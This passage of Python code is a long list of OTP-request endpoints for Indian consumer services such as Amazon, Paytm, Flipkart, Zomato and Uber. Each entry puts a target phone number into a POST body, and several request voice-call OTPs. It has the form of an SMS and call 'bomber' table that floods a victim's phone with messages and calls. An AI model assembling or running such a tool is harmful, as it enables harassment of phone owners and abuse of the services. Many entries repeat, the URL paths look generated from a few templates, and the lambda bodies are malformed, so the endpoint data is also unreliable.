    {'name': 'Amazon SMS', 'url': 'https://amazon.in/api/v1/auth/otpsend', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Rapido WhatsApp', 'url': 'https://rapido.bike/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': '1Mg SMS', 'url': 'https://1mg.com/v3/auth/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Zepto SMS', 'url': 'https://zepto.com/v3/auth/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Pharmeasy WhatsApp', 'url': 'https://pharmeasy.in/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Amazon WhatsApp', 'url': 'https://amazon.in/api/v2/auth/send-otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Rapido WhatsApp', 'url': 'https://rapido.bike/api/v2/login/sendotp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Rapido Call', 'url': 'https://rapido.bike/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Paytm SMS', 'url': 'https://paytm.com/v3/auth/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Tatacapital WhatsApp', 'url': 'https://tatacapital.com/api/v1/customers/sendOtp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Shiprocket Call', 'url': 'https://shiprocket.in/api/v1/customers/sendOtp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Api-Gateway WhatsApp', 'url': 'https://api-gateway.juno.lenskart.com/api/v3/user/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Goibibo WhatsApp', 'url': 'https://goibibo.com/gw/login-register/v1/sendOTP', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Jupiter Call', 'url': 'https://jupiter.money/api/v1/customers/sendOtp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Oyorooms WhatsApp', 'url': 'https://oyorooms.com/api/v3/user/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Oyorooms WhatsApp', 'url': 'https://oyorooms.com/v1/user/otplogin', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Nykaa WhatsApp', 'url': 'https://nykaa.com/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Bigbasket SMS', 'url': 'https://bigbasket.com/api/v3/user/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Wakefit SMS', 'url': 'https://wakefit.co/api/v1/auth/otpsend', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Myntra Call', 'url': 'https://myntra.com/v3/auth/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Blinkit WhatsApp', 'url': 'https://blinkit.com/v3/auth/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Gokwik WhatsApp', 'url': 'https://gokwik.co/api/v1/auth/otpsend', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Goibibo WhatsApp', 'url': 'https://goibibo.com/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Uber SMS', 'url': 'https://uber.com/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Wakefit SMS', 'url': 'https://wakefit.co/api/v2/login/sendotp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Newme SMS', 'url': 'https://newme.asia/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Phonepe WhatsApp', 'url': 'https://phonepe.com/api/v2/login/sendotp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Zivame Call', 'url': 'https://zivame.com/v3/auth/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Khatabook WhatsApp', 'url': 'https://khatabook.com/api/v1/customers/sendOtp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Paytm SMS', 'url': 'https://paytm.com/gw/login-register/v1/sendOTP', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Uber WhatsApp', 'url': 'https://uber.com/api/v1/auth/otpsend', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Makemytrip SMS', 'url': 'https://makemytrip.com/api/v3/user/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Flipkart WhatsApp', 'url': 'https://flipkart.com/gw/login-register/v1/sendOTP', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Makemytrip WhatsApp', 'url': 'https://makemytrip.com/api/v1/auth/otpsend', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Zivame WhatsApp', 'url': 'https://zivame.com/v3/auth/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Myntra WhatsApp', 'url': 'https://myntra.com/v1/user/otplogin', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Blinkit WhatsApp', 'url': 'https://blinkit.com/v3/auth/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Phonepe WhatsApp', 'url': 'https://phonepe.com/api/v1/auth/otpsend', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Rapido SMS', 'url': 'https://rapido.bike/api/v2/login/sendotp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Flipkart WhatsApp', 'url': 'https://flipkart.com/api/v2/auth/send-otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Meesho WhatsApp', 'url': 'https://meesho.com/v1/user/otplogin', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Bigbasket WhatsApp', 'url': 'https://bigbasket.com/api/v2/login/sendotp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Zivame SMS', 'url': 'https://zivame.com/api/v2/login/sendotp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Zomato SMS', 'url': 'https://zomato.com/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Nykaa Call', 'url': 'https://nykaa.com/v3/auth/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Rapido WhatsApp', 'url': 'https://rapido.bike/gw/login-register/v1/sendOTP', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Pharmeasy WhatsApp', 'url': 'https://pharmeasy.in/v1/user/otplogin', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Olacabs SMS', 'url': 'https://olacabs.com/api/v2/login/sendotp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Rapido Call', 'url': 'https://rapido.bike/v3/auth/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Nykaa WhatsApp', 'url': 'https://nykaa.com/api/v2/auth/send-otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': '1Mg Call', 'url': 'https://1mg.com/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Jupiter SMS', 'url': 'https://jupiter.money/api/v1/auth/otpsend', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Amazon SMS', 'url': 'https://amazon.in/api/v2/auth/send-otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Newme Call', 'url': 'https://newme.asia/v1/user/otplogin', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Paytm SMS', 'url': 'https://paytm.com/api/v3/user/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Doubtnut Call', 'url': 'https://doubtnut.com/api/v2/auth/send-otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Pharmeasy Call', 'url': 'https://pharmeasy.in/v1/user/otplogin', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Shiprocket WhatsApp', 'url': 'https://shiprocket.in/api/v1/auth/otpsend', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Swiggy SMS', 'url': 'https://swiggy.com/api/v2/login/sendotp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Zomato SMS', 'url': 'https://zomato.com/api/v2/login/sendotp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Paytm SMS', 'url': 'https://paytm.com/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Gokwik SMS', 'url': 'https://gokwik.co/v3/auth/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Blinkit SMS', 'url': 'https://blinkit.com/api/v1/customers/sendOtp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Oyorooms Call', 'url': 'https://oyorooms.com/api/v1/customers/sendOtp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Cred WhatsApp', 'url': 'https://cred.club/api/v3/user/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Newme WhatsApp', 'url': 'https://newme.asia/api/v3/user/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Cred WhatsApp', 'url': 'https://cred.club/v1/user/otplogin', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Newme SMS', 'url': 'https://newme.asia/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Flipkart Call', 'url': 'https://flipkart.com/v1/user/otplogin', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Oyorooms SMS', 'url': 'https://oyorooms.com/api/v2/auth/send-otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Amazon WhatsApp', 'url': 'https://amazon.in/gw/login-register/v1/sendOTP', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Doubtnut SMS', 'url': 'https://doubtnut.com/api/v2/auth/send-otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Bigbasket SMS', 'url': 'https://bigbasket.com/gw/login-register/v1/sendOTP', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Goibibo WhatsApp', 'url': 'https://goibibo.com/v1/user/otplogin', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Phonepe SMS', 'url': 'https://phonepe.com/gw/login-register/v1/sendOTP', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Zivame SMS', 'url': 'https://zivame.com/api/v1/auth/otpsend', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Jupiter SMS', 'url': 'https://jupiter.money/api/v2/auth/send-otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Blinkit SMS', 'url': 'https://blinkit.com/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Gokwik WhatsApp', 'url': 'https://gokwik.co/v3/auth/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Newme WhatsApp', 'url': 'https://newme.asia/api/v3/user/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Ajio WhatsApp', 'url': 'https://ajio.com/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Zomato WhatsApp', 'url': 'https://zomato.com/v3/auth/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Zepto WhatsApp', 'url': 'https://zepto.com/api/v2/auth/send-otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Instamart SMS', 'url': 'https://instamart.com/api/v2/auth/send-otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Doubtnut SMS', 'url': 'https://doubtnut.com/v3/auth/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Paytm SMS', 'url': 'https://paytm.com/api/v2/login/sendotp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Pokerbaazi SMS', 'url': 'https://pokerbaazi.com/api/v1/customers/sendOtp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Pokerbaazi SMS', 'url': 'https://pokerbaazi.com/gw/login-register/v1/sendOTP', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Blinkit WhatsApp', 'url': 'https://blinkit.com/v3/auth/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Gokwik WhatsApp', 'url': 'https://gokwik.co/api/v1/auth/otpsend', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Phonepe WhatsApp', 'url': 'https://phonepe.com/api/v3/user/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Tatacapital WhatsApp', 'url': 'https://tatacapital.com/v1/user/otplogin', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Api-Gateway WhatsApp', 'url': 'https://api-gateway.juno.lenskart.com/api/v1/auth/otpsend', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Amazon Call', 'url': 'https://amazon.in/v3/auth/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Shiprocket Call', 'url': 'https://shiprocket.in/api/v1/customers/sendOtp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Flipkart SMS', 'url': 'https://flipkart.com/api/v2/login/sendotp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Meesho SMS', 'url': 'https://meesho.com/v3/auth/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Swiggy Call', 'url': 'https://swiggy.com/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Zivame Call', 'url': 'https://zivame.com/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': '1Mg SMS', 'url': 'https://1mg.com/v1/user/otplogin', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Phonepe SMS', 'url': 'https://phonepe.com/api/v2/auth/send-otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Zomato SMS', 'url': 'https://zomato.com/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Jupiter Call', 'url': 'https://jupiter.money/api/v2/login/sendotp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Myntra Call', 'url': 'https://myntra.com/api/v3/user/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Tatacapital SMS', 'url': 'https://tatacapital.com/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Olacabs SMS', 'url': 'https://olacabs.com/api/v2/auth/send-otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Instamart WhatsApp', 'url': 'https://instamart.com/gw/login-register/v1/sendOTP', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Blinkit SMS', 'url': 'https://blinkit.com/api/v3/user/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Shiprocket WhatsApp', 'url': 'https://shiprocket.in/v1/user/otplogin', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Bigbasket WhatsApp', 'url': 'https://bigbasket.com/api/v3/user/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Uber Call', 'url': 'https://uber.com/api/v2/auth/send-otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Dmart SMS', 'url': 'https://dmart.ready.in/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Khatabook SMS', 'url': 'https://khatabook.com/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Newme Call', 'url': 'https://newme.asia/api/v1/auth/otpsend', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Makemytrip SMS', 'url': 'https://makemytrip.com/v1/user/otplogin', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Tatacapital WhatsApp', 'url': 'https://tatacapital.com/v1/user/otplogin', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Doubtnut WhatsApp', 'url': 'https://doubtnut.com/api/v2/login/sendotp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Nykaa WhatsApp', 'url': 'https://nykaa.com/gw/login-register/v1/sendOTP', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Pharmeasy SMS', 'url': 'https://pharmeasy.in/api/v3/user/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Gokwik SMS', 'url': 'https://gokwik.co/api/v1/customers/sendOtp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Tatacapital Call', 'url': 'https://tatacapital.com/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Khatabook WhatsApp', 'url': 'https://khatabook.com/api/v1/customers/sendOtp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Zomato Call', 'url': 'https://zomato.com/v3/auth/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Uber SMS', 'url': 'https://uber.com/api/v2/login/sendotp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Instamart SMS', 'url': 'https://instamart.com/api/v1/auth/otpsend', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Pharmeasy Call', 'url': 'https://pharmeasy.in/api/v2/auth/send-otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Meesho SMS', 'url': 'https://meesho.com/gw/login-register/v1/sendOTP', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Jupiter SMS', 'url': 'https://jupiter.money/api/v2/auth/send-otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Flipkart WhatsApp', 'url': 'https://flipkart.com/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Wakefit WhatsApp', 'url': 'https://wakefit.co/gw/login-register/v1/sendOTP', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Bigbasket Call', 'url': 'https://bigbasket.com/api/v1/auth/otpsend', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Meesho SMS', 'url': 'https://meesho.com/api/v2/auth/send-otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Pharmeasy Call', 'url': 'https://pharmeasy.in/v3/auth/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Meesho WhatsApp', 'url': 'https://meesho.com/gw/login-register/v1/sendOTP', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Ajio WhatsApp', 'url': 'https://ajio.com/gw/login-register/v1/sendOTP', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Zepto WhatsApp', 'url': 'https://zepto.com/api/v1/customers/sendOtp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Wakefit WhatsApp', 'url': 'https://wakefit.co/v1/user/otplogin', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Newme WhatsApp', 'url': 'https://newme.asia/api/v1/customers/sendOtp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Khatabook Call', 'url': 'https://khatabook.com/api/v3/user/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Pokerbaazi WhatsApp', 'url': 'https://pokerbaazi.com/api/v2/login/sendotp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Doubtnut Call', 'url': 'https://doubtnut.com/api/v1/auth/otpsend', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
